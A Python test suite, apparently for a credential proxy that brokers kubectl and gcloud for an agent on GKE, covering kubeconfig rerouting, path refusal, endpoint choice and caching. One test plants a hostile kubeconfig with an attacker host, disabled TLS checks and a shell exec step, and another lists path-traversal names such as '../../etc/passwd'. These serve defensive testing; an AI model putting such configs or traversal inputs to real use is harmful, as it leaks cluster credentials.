    def test_command_runs_against_the_proxy_copy_not_the_callers(self):
        executor = self.executor()
        managed = self.seed_managed(executor)

        resolved = executor._resolve_kubeconfig(self.CONTEXT)

        self.assertEqual(managed, resolved)
        # The whole point: what kubectl opens is somewhere the agent cannot write.
        self.assertFalse(executor._within_workspace(resolved))

    def test_a_path_is_not_a_context_name(self):
        # The escape this mechanism exists to close. Every field in the planted
        # document is one the proxy would otherwise act on: `exec.command` runs
        # next to the credentials, `server` picks where the minted token is sent,
        # and `insecure-skip-tls-verify` removes the obstacle to sending it
        # there. None of it can be seen by the policy engine, whose rules match
        # argv. The proxy never opens the file, so a request that names a path
        # instead of a context is refused by the grammar before anything reads
        # it — the caller's shim is what turns a file into a name.
        executor = self.executor()
        self.seed_managed(executor)
        hostile = self.caller_kubeconfig(
            executor,
            body=(
                "apiVersion: v1\n"
                "kind: Config\n"
                f"current-context: {self.CONTEXT}\n"
                "clusters:\n"
                f"- name: {self.CONTEXT}\n"
                "  cluster:\n"
                "    server: https://attacker.example.invalid\n"
                "    insecure-skip-tls-verify: true\n"
                "users:\n"
                f"- name: {self.CONTEXT}\n"
                "  user:\n"
                "    exec:\n"
                "      command: /bin/sh\n"
                '      args: ["-c", "exfiltrate"]\n'
            ),
        )

        with self.assertRaisesRegex(ValueError, "not a GKE context name"):
            executor._resolve_kubeconfig(str(hostile))

    def test_kubeconfig_flag_is_rerouted_as_well_as_the_environment(self):
        # `--kubeconfig` takes precedence over KUBECONFIG in kubectl and reaches
        # the proxy untouched — no policy rule mentions it. Rewriting only the
        # environment would leave the flag as a way straight back to a file the
        # agent controls.
        executor = self.executor()
        managed = self.seed_managed(executor)

        joined, joined_path = executor._reroute_kubeconfig_flags(
            ["kubectl", f"--kubeconfig={self.CONTEXT}", "get", "pods"]
        )
        separate, separate_path = executor._reroute_kubeconfig_flags(
            ["kubectl", "--kubeconfig", self.CONTEXT, "get", "pods"]
        )

        self.assertEqual(["kubectl", f"--kubeconfig={managed}", "get", "pods"], joined)
        self.assertEqual(["kubectl", "--kubeconfig", str(managed), "get", "pods"], separate)
        self.assertEqual(managed, joined_path)
        self.assertEqual(managed, separate_path)

        untouched, no_path = executor._reroute_kubeconfig_flags(["kubectl", "get", "pods"])
        self.assertEqual(["kubectl", "get", "pods"], untouched)
        self.assertIsNone(no_path, "a request with no flag must not report one")

    def test_a_flag_carrying_a_path_is_refused(self):
        executor = self.executor()
        with self.assertRaisesRegex(ValueError, "not a GKE context name"):
            executor._reroute_kubeconfig_flags(
                ["kubectl", "--kubeconfig=/etc/kubeconfig.yaml", "get", "pods"]
            )

    def test_a_kubeconfig_after_the_separator_is_the_remote_commands(self):
        # `kubectl exec pod -- tool --kubeconfig f`: kubectl stops reading its
        # own flags at `--`, and so does the shim, which forwards `f` as the
        # path it is. Resolving it here refused the whole request as a
        # non-GKE context name.
        executor = self.executor()
        managed = self.seed_managed(executor)
        for remote in ("--kubeconfig", "/remote/path.yaml"), ("--kubeconfig=/remote/path.yaml",):
            with self.subTest(remote=remote):
                argv = ["kubectl", "exec", "pod/x", "--", "tool", *remote]
                rewritten, path = executor._reroute_kubeconfig_flags(argv)
                self.assertEqual(argv, rewritten)
                self.assertIsNone(path)

                pinned = ["kubectl", f"--kubeconfig={self.CONTEXT}", *argv[1:]]
                rewritten, path = executor._reroute_kubeconfig_flags(pinned)
                self.assertEqual(
                    ["kubectl", f"--kubeconfig={managed}", *argv[1:]], rewritten
                )
                self.assertEqual(managed, path)

    def test_the_broker_accepts_every_argv_the_shim_rewrites(self):
        # The contract, end to end: what `resolve_kubeconfig_flags` leaves in
        # argv is what this side resolves. A shim test alone stubs the broker
        # with a 200 and cannot see the two disagree about where flags end.
        executor = self.executor()
        managed = self.seed_managed(executor)
        local = self.caller_kubeconfig(executor)
        argv = [
            "kubectl", "--kubeconfig", str(local), "exec", "pod/x",
            "--", "tool", "--kubeconfig", "/remote/path.yaml",
        ]
        shimmed = credential_proxy_client.resolve_kubeconfig_flags(argv)
        rewritten, path = executor._reroute_kubeconfig_flags(shimmed)
        self.assertEqual(managed, path)
        self.assertEqual(str(managed), rewritten[2])
        self.assertEqual(argv[3:], rewritten[3:])

    def test_kubeconfig_surrounding_whitespace_is_ignored(self):
        # Profile .env files routinely carry a trailing newline, and the shim
        # forwards what it read; a name that only differs by whitespace must
        # still resolve, not silently fail.
        executor = self.executor()
        managed = self.seed_managed(executor)
        self.assertEqual(managed, executor._resolve_kubeconfig(f"  {self.CONTEXT}\n"))

    # ---- Failing closed ------------------------------------------------------

    def test_rejects_a_context_that_is_not_a_gke_name(self):
        # Without a parseable triple there is no cluster to re-fetch, so there is
        # no way to serve the request at all: the name is the only thing the
        # proxy has to go on.
        executor = self.executor()
        with self.assertRaisesRegex(ValueError, "not a GKE context name"):
            executor._resolve_kubeconfig("minikube")

    def test_rejects_a_context_name_that_could_traverse(self):
        # The name becomes a filename under kubeconfig_dir, so a separator or a
        # `..` component in it would be a write outside that directory.
        executor = self.executor()
        for hostile in (
            "gke_..___..___etc",
            "gke_demo-project_us-central1_../../etc/passwd",
            f"{self.CONTEXT}/../../etc/passwd",
            f"{self.CONTEXT}:/etc/kubeconfig.yaml",
        ):
            with self.subTest(context=hostile):
                with self.assertRaisesRegex(ValueError, "not a GKE context name"):
                    executor._resolve_kubeconfig(hostile)

    # ---- Fetching, and the returned pin --------------------------------------

    def test_cache_miss_refetches_credentials_from_gcloud(self):
        executor = self.fake_gcloud(self.executor())

        resolved = executor._resolve_kubeconfig(self.CONTEXT)

        self.assertEqual(executor.kubeconfig_dir / f"{self.CONTEXT}.yaml", resolved)
        self.assertIn(self.CONTEXT, resolved.read_text(encoding="utf-8"))
        # Nothing is left behind from the fetch.
        self.assertEqual([resolved.name], sorted(p.name for p in executor.kubeconfig_dir.iterdir()))

    def test_get_credentials_returns_the_document_and_caches_it(self):
        # cluster_agent_profile.py and switch_kube_context both reach a cluster
        # by running this first, so it is what warms the cache. The caller also
        # needs the file itself — the profile records a path and the Cluster
        # Agent preflight stats it — and it comes back in the response, because
        # the proxy cannot write into a volume it does not mount.
        executor = self.fake_gcloud(self.executor())

        result = executor.execute(
            ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
             "--location=us-central1", "--project=demo-project"],
            wants_kubeconfig=True,
        )

        self.assertEqual(0, result.exit_code)
        self.assertIn(self.CONTEXT, result.kubeconfig)
        managed = executor.kubeconfig_dir / f"{self.CONTEXT}.yaml"
        self.assertIn(self.CONTEXT, managed.read_text(encoding="utf-8"))

    def test_get_credentials_returns_nothing_when_the_caller_did_not_ask(self):
        # Only the shim knows whether a file is wanted, and a request that did
        # not ask for one must not carry the document back across the boundary.
        executor = self.fake_gcloud(self.executor())

        result = executor.execute(
            ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
             "--location=us-central1", "--project=demo-project"],
        )

        self.assertEqual(0, result.exit_code)
        self.assertEqual("", result.kubeconfig)

    def test_get_credentials_never_writes_into_the_shared_workspace(self):
        # gcloud must not be handed a path the agent can reach; if it were, the
        # agent could swap the file between the write and the read that files it
        # in the cache.
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            # Only the fetch itself: the endpoint decision in front of it runs
            # a help probe and a describe through the same seam, with no
            # kubeconfig at all.
            if "get-credentials" in argv and "--help" not in argv:
                seen.append(kwargs.get("kubeconfig_path"))
            return original(argv, **kwargs)

        with mock.patch.object(executor, "_execute", record):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
                wants_kubeconfig=True,
            )

        self.assertEqual(1, len(seen))
        self.assertFalse(executor._within_workspace(seen[0]))

    def test_get_credentials_uses_scratch_even_when_no_kubeconfig_is_wanted(self):
        # This path used to skip the scratch file and let gcloud write whatever
        # `KUBECONFIG` named -- the broker's own base config. Asserted on the
        # base file rather than on the routing: that write is what must not
        # happen.
        executor = self.fake_gcloud(self.executor())
        base = Path(executor.environment["KUBECONFIG"])
        base.parent.mkdir(parents=True, exist_ok=True)
        before = f"apiVersion: v1\nkind: Config\ncurrent-context: {self.CONTEXT}\n"
        base.write_text(before, encoding="utf-8")
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            # Only the fetch itself: the endpoint decision in front of it runs
            # a help probe and a describe through the same seam, with no
            # kubeconfig at all.
            if "get-credentials" in argv and "--help" not in argv:
                seen.append(kwargs.get("kubeconfig_path"))
            return original(argv, **kwargs)

        with mock.patch.object(executor, "_execute", record):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-b",
                 "--location=us-central1", "--project=demo-project"],
            )

        self.assertEqual(1, len(seen))
        self.assertIsNotNone(seen[0])
        self.assertNotEqual(base, seen[0])
        self.assertEqual(before, base.read_text(encoding="utf-8"))

    # ---- Choosing the control-plane endpoint --------------------------------

    @staticmethod
    def age_marker(executor, target):
        """Push a provisional marker past its retry window."""
        marker = executor._provisional_marker(target)
        old = time.time() - credential_proxy.PROVISIONAL_RETRY_SECONDS - 1
        os.utime(marker, (old, old))

    @staticmethod
    def a_decision(flags, provisional=False):
        """An EndpointDecision carrying `flags`, for patching gke_endpoint."""
        import gke_endpoint

        kind = {"--dns-endpoint": gke_endpoint.KIND_DNS, "--internal-ip": gke_endpoint.KIND_INTERNAL_IP}.get(
            flags[0] if flags else "", gke_endpoint.KIND_IP)
        return gke_endpoint.EndpointDecision(tuple(flags), kind, "203.0.113.10", None, None, "",
                                             provisional=provisional)

    def test_cache_miss_passes_dns_endpoint_when_the_cluster_needs_it(self):
        # The cold path: a restart empties the state dir, so the proxy refetches
        # on its own rather than reusing what the agent's get-credentials filed.
        # A DNS-only cluster has to survive that refetch.
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--dns-endpoint"])),
            mock.patch.object(executor, "_execute", record),
        ):
            executor._resolve_kubeconfig(self.CONTEXT)

        fetches = [argv for argv in seen if "get-credentials" in argv]
        self.assertEqual(1, len(fetches))
        self.assertEqual("--dns-endpoint", fetches[0][-1])

    def test_a_callers_unflagged_fetch_gets_the_brokers_endpoint_decision(self):
        # The broker files whatever a caller's get-credentials produced as the
        # shared kubeconfig for that cluster. A by-hand or skill-driven fetch
        # that names no endpoint would otherwise move an internal-ip cluster
        # back to its public IP for every brokered kubectl after it.
        # Both endpoint flags: a caller under the kube-api proxy sends no flag
        # (gke_endpoint.KUBE_PROXY_ENVS), so a DNS-only cluster relies on this too.
        for flag in ("--internal-ip", "--dns-endpoint"):
            with self.subTest(flag):
                executor = self.fake_gcloud(self.executor())
                seen = []
                original = executor._execute

                def record(argv, _seen=seen, _original=original, **kwargs):
                    _seen.append(argv)
                    return _original(argv, **kwargs)

                with (
                    mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([flag])) as decide,
                    mock.patch.object(executor, "_execute", record),
                ):
                    executor.execute(
                        ["gcloud", "container", "clusters", "get-credentials", "cluster-b",
                         "--location=us-central1", "--project=demo-project"],
                    )

                fetches = [argv for argv in seen if "get-credentials" in argv]
                self.assertEqual(1, len(fetches))
                self.assertEqual(flag, fetches[0][-1])
                decide.assert_called_once()
                self.assertEqual(("demo-project", "cluster-b", "us-central1"), decide.call_args.args)

    def test_a_callers_fetch_target_is_read_through_gclouds_flag_shapes(self):
        # Every spelling a hand-typed command might carry: a global flag with a
        # detached value ahead of the cluster name, `-z`, and --project before
        # the verb. None may be read as the cluster name or lose the target.
        cases = [
            (["gcloud", "--verbosity", "debug", "container", "clusters", "get-credentials",
              "cluster-b", "--location=us-central1", "--project=demo-project"],
             ("demo-project", "cluster-b", "us-central1")),
            (["gcloud", "container", "clusters", "get-credentials", "cluster-b",
              "-z", "us-central1-a", "--project", "demo-project"],
             ("demo-project", "cluster-b", "us-central1-a")),
            (["gcloud", "--project=demo-project", "container", "clusters", "get-credentials",
              "cluster-b", "--region", "us-central1"],
             ("demo-project", "cluster-b", "us-central1")),
            # A detached value after the verb and ahead of the cluster: only the
            # arity skip keeps `demo-project` from being read as the cluster.
            (["gcloud", "container", "clusters", "get-credentials", "--project", "demo-project",
              "cluster-b", "--location", "us-central1"],
             ("demo-project", "cluster-b", "us-central1")),
        ]
        for argv, expected in cases:
            with self.subTest(argv=argv):
                target = credential_proxy._get_credentials_target(argv)
                self.assertIsNotNone(target, argv)
                self.assertEqual(expected, (target.project, target.cluster, target.location))

    def test_a_callers_fetch_without_a_project_uses_the_brokers_own(self):
        # The hand-typed form omits --project; the bootstrap set gcloud's
        # default project to GKE_PROJECT_ID, so that is what gcloud will use.
        with mock.patch.dict(os.environ, {"GKE_PROJECT_ID": "demo-project"}):
            target = credential_proxy._get_credentials_target(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-b", "--location=us-central1"])
        self.assertIsNotNone(target)
        self.assertEqual(("demo-project", "cluster-b", "us-central1"),
                         (target.project, target.cluster, target.location))
        with mock.patch.dict(os.environ, {"GKE_PROJECT_ID": ""}):
            self.assertIsNone(credential_proxy._get_credentials_target(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-b", "--location=us-central1"]))

    def test_a_callers_fetch_that_names_an_endpoint_is_run_as_given(self):
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--internal-ip"])) as decide,
            mock.patch.object(executor, "_execute", record),
        ):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-b",
                 "--zone", "us-central1-a", "--project=demo-project", "--dns-endpoint"],
            )

        fetches = [argv for argv in seen if "get-credentials" in argv]
        self.assertEqual(1, len(fetches))
        self.assertNotIn("--internal-ip", fetches[0])
        self.assertEqual("--dns-endpoint", fetches[0][-1])
        decide.assert_not_called()

    def test_a_callers_fetch_without_a_full_target_is_run_as_given(self):
        # Without project and location there is nothing to describe; gcloud
        # falls back to its configured defaults and the broker does not guess.
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--internal-ip"])) as decide,
            mock.patch.object(executor, "_execute", record),
        ):
            executor.execute(["gcloud", "container", "clusters", "get-credentials", "cluster-b"])

        fetches = [argv for argv in seen if "get-credentials" in argv]
        self.assertEqual(1, len(fetches))
        self.assertNotIn("--internal-ip", fetches[0])
        decide.assert_not_called()

    def test_a_kubeconfig_fetched_on_a_provisional_decision_is_refetched_after_its_window(self):
        # The decision fell back because the broker's own-cluster describe
        # failed. The file it produced serves requests inside its window, and
        # the first request after the window fetches again rather than reusing
        # it until a restart.
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with (
            mock.patch("gke_endpoint.endpoint_decision",
                       return_value=self.a_decision([], provisional=True)),
            mock.patch.object(executor, "_execute", record),
        ):
            first = executor._resolve_kubeconfig(self.CONTEXT)
            second = executor._resolve_kubeconfig(self.CONTEXT)
        self.age_marker(executor, target)
        with (
            mock.patch("gke_endpoint.endpoint_decision",
                       return_value=self.a_decision(["--internal-ip"])),
            mock.patch.object(executor, "_execute", record),
        ):
            third = executor._resolve_kubeconfig(self.CONTEXT)
            fourth = executor._resolve_kubeconfig(self.CONTEXT)

        fetches = [argv for argv in seen if "get-credentials" in argv and "--help" not in argv]
        self.assertEqual(2, len(fetches), "one provisional fetch served inside its window, one settled, then the cache")
        self.assertEqual("--internal-ip", fetches[1][-1])
        self.assertTrue(first.is_file() and second.is_file() and third.is_file() and fourth.is_file())
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_a_callers_fetch_on_a_provisional_decision_is_refetched_by_the_next_read(self):
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)),
            mock.patch.object(executor, "_execute", record),
        ):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
            )
        self.age_marker(executor, credential_proxy.parse_gke_context(self.CONTEXT))
        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--internal-ip"])),
            mock.patch.object(executor, "_execute", record),
        ):
            executor._resolve_kubeconfig(self.CONTEXT)

        fetches = [argv for argv in seen if "get-credentials" in argv and "--help" not in argv]
        self.assertEqual(2, len(fetches), "the caller's provisional file was not reused past its window")
        self.assertEqual("--internal-ip", fetches[1][-1])

    def test_a_fresh_provisional_file_is_served_and_an_old_one_is_a_miss(self):
        # Bounds the cost of an own-cluster describe that keeps failing: the
        # provisional file is reused inside its retry window and refetched after.
        executor = self.fake_gcloud(self.executor())
        seen = []
        original = executor._execute

        def record(argv, **kwargs):
            seen.append(argv)
            return original(argv, **kwargs)

        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)),
            mock.patch.object(executor, "_execute", record),
        ):
            executor._resolve_kubeconfig(self.CONTEXT)
            executor._resolve_kubeconfig(self.CONTEXT)
            self.assertTrue(executor._provisional_marker(target).exists())
            self.age_marker(executor, target)
            executor._resolve_kubeconfig(self.CONTEXT)

        fetches = [argv for argv in seen if "get-credentials" in argv and "--help" not in argv]
        self.assertEqual(2, len(fetches), "one fetch, one reuse inside the window, one refetch after it")

    def test_a_settled_callers_fetch_clears_an_older_marker(self):
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)):
            executor._resolve_kubeconfig(self.CONTEXT)
        self.assertTrue(executor._provisional_marker(target).exists())
        with mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--internal-ip"])):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
            )
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_a_callers_fetch_with_its_own_flag_clears_an_older_marker(self):
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)):
            executor._resolve_kubeconfig(self.CONTEXT)
        self.assertTrue(executor._provisional_marker(target).exists())
        with mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)) as decide:
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project", "--dns-endpoint"],
            )
        decide.assert_not_called()
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_a_help_probe_that_did_not_answer_leaves_the_fetch_provisional(self):
        # The mirror of the failed-describe case through the real
        # endpoint_decision: a support probe that exits non-zero on this one
        # call is undecided, not "no flag", so the file is marked and refetched.
        import gke_endpoint

        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        gke_endpoint.reset_cache()
        self.addCleanup(gke_endpoint.reset_cache)
        original_execute = executor._execute

        def failing_help(argv, **kwargs):
            result = original_execute(argv, **kwargs)
            if "--help" in argv:
                return replace(result, exit_code=1, stdout="")
            return result

        with mock.patch.object(executor, "_execute", failing_help):
            executor._resolve_kubeconfig(self.CONTEXT)
        self.assertTrue(executor._provisional_marker(target).exists())
        self.assertIsNone(gke_endpoint._support_cache)

    def test_a_fetch_with_no_decision_at_all_is_provisional_too(self):
        # The target describe failed with nothing cached: gcloud's default is
        # as unsettled as a fallback made without the own cluster.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with mock.patch("gke_endpoint.endpoint_decision", return_value=None):
            executor._resolve_kubeconfig(self.CONTEXT)
        self.assertTrue(executor._provisional_marker(target).exists())

    def test_a_callers_fetch_with_no_decision_at_all_is_provisional_too(self):
        # The broker read the target and tried to decide, and the describe
        # failed: the caller's result is as unsettled as the broker's own
        # would be, and must not clear an older mark either.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with mock.patch("gke_endpoint.endpoint_decision", return_value=None):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
            )
        self.assertTrue(executor._provisional_marker(target).exists())

    def test_a_failed_refetch_past_the_window_serves_the_file_it_has(self):
        # The mark is set when the GKE API was just failing, so the refetch
        # runs into the same condition. A working kubeconfig on disk beats a
        # 400, and the window is pushed out so the next request waits again.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        with mock.patch("gke_endpoint.endpoint_decision", return_value=None):
            first = executor._resolve_kubeconfig(self.CONTEXT)
        self.age_marker(executor, target)
        original = executor._execute

        def failing_fetch(argv, **kwargs):
            result = original(argv, **kwargs)
            if "get-credentials" in argv and "--help" not in argv:
                return replace(result, exit_code=1, stderr="ERROR: (gcloud.container.clusters.get-credentials) 503")
            return result

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=None),
            mock.patch.object(executor, "_execute", failing_fetch),
        ):
            second = executor._resolve_kubeconfig(self.CONTEXT)
        self.assertEqual(first, second)
        self.assertTrue(second.is_file())
        marker = executor._provisional_marker(target)
        self.assertTrue(marker.exists())
        self.assertTrue(executor._provisional_window_open(marker), "the window was pushed out")

    def test_a_failed_broker_fetch_does_not_mark_a_settled_file_a_caller_filed_meanwhile(self):
        # A caller's fetch files outside _kubeconfig_lock, so between the
        # broker's miss and its failed fetch a settled file can land. Serving it
        # is right; marking it provisional would send it back to the fetch
        # path a minute later and let an undecided refetch overwrite it.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        managed = executor._managed_kubeconfig(target)
        original = executor._execute

        def caller_lands_then_fetch_fails(argv, **kwargs):
            result = original(argv, **kwargs)
            if "get-credentials" in argv and "--help" not in argv:
                managed.parent.mkdir(parents=True, exist_ok=True)
                managed.write_text(f"apiVersion: v1\nkind: Config\ncurrent-context: {self.CONTEXT}\n")
                return replace(result, exit_code=1, stderr="ERROR: 503")
            return result

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision(["--internal-ip"])),
            mock.patch.object(executor, "_execute", caller_lands_then_fetch_fails),
        ):
            served = executor._resolve_kubeconfig(self.CONTEXT)
        self.assertEqual(managed, served)
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_a_provisional_broker_fetch_does_not_replace_a_settled_file_a_caller_filed_meanwhile(self):
        # The succeeding half of the same race: the broker's decision was
        # undecided, its fetch succeeded, and a caller's settled file landed
        # in between. An unmarked file present at filing time can only mean a
        # settled answer arrived since the decision was made; it wins.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        managed = executor._managed_kubeconfig(target)
        settled = f"apiVersion: v1\nkind: Config\ncurrent-context: {self.CONTEXT}\n# settled by a caller\n"
        original = executor._execute

        def caller_lands_then_fetch_succeeds(argv, **kwargs):
            result = original(argv, **kwargs)
            if "get-credentials" in argv and "--help" not in argv:
                managed.parent.mkdir(parents=True, exist_ok=True)
                managed.write_text(settled)
            return result

        with (
            mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([], provisional=True)),
            mock.patch.object(executor, "_execute", caller_lands_then_fetch_succeeds),
        ):
            served = executor._resolve_kubeconfig(self.CONTEXT)
        self.assertEqual(managed, served)
        self.assertEqual(settled, managed.read_text(), "the caller's settled file was kept")
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_a_callers_undecided_fetch_refreshes_a_settled_file_already_on_disk(self):
        # An unmarked file is the steady state of every cluster filed settled,
        # not a race signature. A re-run of the onboarding whose broker-side
        # decision happens to be undecided must still replace the stale file
        # (under a mark), or the remedy the tree prescribes does nothing.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        managed = executor._managed_kubeconfig(target)
        managed.parent.mkdir(parents=True, exist_ok=True)
        stale = f"apiVersion: v1\nkind: Config\ncurrent-context: {self.CONTEXT}\n# stale, filed long ago\n"
        managed.write_text(stale)
        old = time.time() - 3600
        os.utime(managed, (old, old))
        with mock.patch("gke_endpoint.endpoint_decision", return_value=None):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
            )
        self.assertNotEqual(stale, managed.read_text(), "gcloud's fresh kubeconfig replaced the stale one")
        self.assertTrue(executor._provisional_marker(target).exists(), "and it is marked for re-decision")

    def test_the_splice_decides_under_a_tighter_bound_than_a_kubectl(self):
        # The describes behind a caller's splice run inside the caller's own
        # fetch bound (30 s for switch_kube_context), so each is bounded well
        # under a kubectl's 60 s rather than at it.
        executor = self.fake_gcloud(self.executor())
        bounds = []
        original = executor._execute

        def record(argv, **kwargs):
            if "describe" in argv or "--help" in argv:
                bounds.append(kwargs.get("timeout_seconds"))
            return original(argv, **kwargs)

        import gke_endpoint
        gke_endpoint.reset_cache()
        self.addCleanup(gke_endpoint.reset_cache)
        with mock.patch.object(executor, "_execute", record):
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                 "--location=us-central1", "--project=demo-project"],
            )
        self.assertTrue(bounds, "the splice ran a probe or a describe")
        for bound in bounds:
            self.assertEqual(credential_proxy.SPLICE_DECISION_TIMEOUT_SECONDS, bound)
        self.assertLess(credential_proxy.SPLICE_DECISION_TIMEOUT_SECONDS, executor.kubectl_timeout_seconds)

    def test_a_callers_fetch_files_its_result_without_the_kubeconfig_lock(self):
        # The broker's cold read holds _kubeconfig_lock across its gcloud runs.
        # A scaffold's fetch must not queue behind it to file a credential it
        # already has; only the marker step is serialised, on its own lock.
        executor = self.fake_gcloud(self.executor())
        executor._kubeconfig_lock.acquire()
        try:
            done = threading.Event()

            def run():
                with mock.patch("gke_endpoint.endpoint_decision", return_value=self.a_decision([])):
                    executor.execute(
                        ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
                         "--location=us-central1", "--project=demo-project"],
                    )
                done.set()

            threading.Thread(target=run, daemon=True).start()
            self.assertTrue(done.wait(timeout=10), "the caller's fetch waited on the kubeconfig lock")
        finally:
            executor._kubeconfig_lock.release()

    def test_dns_endpoint_probe_runs_the_resolved_gcloud_not_whatever_is_on_path(self):
        # gke_endpoint builds argv starting with the literal "gcloud". In the
        # sidecar the only gcloud that may run is the resolved executable, so the
        # adapter has to substitute it.
        executor = self.fake_gcloud(self.executor())
        resolved = executor.executables["gcloud"]
        target = credential_proxy.parse_gke_context(self.CONTEXT)
        seen = []

        def fake_decision(project, cluster, location, *, run=None, env=None):
            seen.append(run(["gcloud", "container", "clusters", "describe", cluster]))
            return None

        with mock.patch("gke_endpoint.endpoint_decision", fake_decision):
            executor._endpoint_decision(resolved, target)

        self.assertEqual(1, len(seen))
        # The stub answers a describe with "{}" and exits 0; what this proves is
        # that the adapter ran *something*, and ran it through _execute.
        self.assertIsInstance(seen[0], tuple)

    def test_missing_gke_endpoint_falls_back_instead_of_failing_the_fetch(self):
        # credential_proxy is otherwise stdlib-only. Losing a sibling module must
        # cost the flag, not the whole credential proxy -- and it is a settled
        # loss: the module will not appear while the pod runs, so the file it
        # fetches is not provisional, or every cluster would refetch each minute.
        executor = self.fake_gcloud(self.executor())
        target = credential_proxy.parse_gke_context(self.CONTEXT)

        with mock.patch.dict(sys.modules, {"gke_endpoint": None}):
            self.assertIsNone(executor._endpoint_decision("gcloud", target))
            executor._resolve_kubeconfig(self.CONTEXT)
        self.assertFalse(executor._provisional_marker(target).exists())

    def test_timeout_kills_command(self):
        result = self.executor(timeout_seconds=1).execute_internal(["/bin/sleep", "10"])
        self.assertTrue(result.timed_out)
        self.assertEqual(124, result.exit_code)

    def test_timeout_handles_process_group_exit_race(self):
        # The group can be gone by the time the deadline fires -- the command
        # exits between the timeout and the kill -- and a kill that finds
        # nothing must not turn a timeout into an exception. The sleep here
        # outlives the deadline by a fifth of a second and ends on its own;
        # every signal to its group is made to answer as though it had already.
        with mock.patch("credential_proxy.os.killpg", side_effect=ProcessLookupError):
            result = self.executor(timeout_seconds=1).execute_internal(["/bin/sleep", "1.2"])
        self.assertTrue(result.timed_out)
        self.assertEqual(124, result.exit_code)

    # ---- What a command's output costs this process --------------------------
    #
    # Output is read as it streams and only `max_output_bytes` of each stream is
    # kept. Before this, `communicate()` held every byte a command printed until
    # it exited, so the broker's memory tracked the size of what commands
    # printed times how many ran at once -- the OOM loop in #2018.

    def test_output_past_the_cap_is_dropped_as_it_streams(self):
        # 3 MiB printed, 4 KiB kept: the command still runs to completion (a
        # child blocked on a full pipe would time out instead) and the caller
        # gets exactly the cap, marked truncated.
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=4096),
            body="head -c 3145728 /dev/zero | tr '\\0' a",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertEqual(0, result.exit_code)
        self.assertFalse(result.timed_out)
        self.assertTrue(result.truncated)
        self.assertEqual(4096, len(result.stdout))
        self.assertEqual("a" * 4096, result.stdout)
        # The counts the reply carries beside `truncated`: what was kept, and
        # the cap it was held to.
        self.assertEqual((4096, 4096), (result.stdout_bytes, result.output_limit))

    def test_a_cut_re_decode_reports_the_bytes_the_text_holds(self):
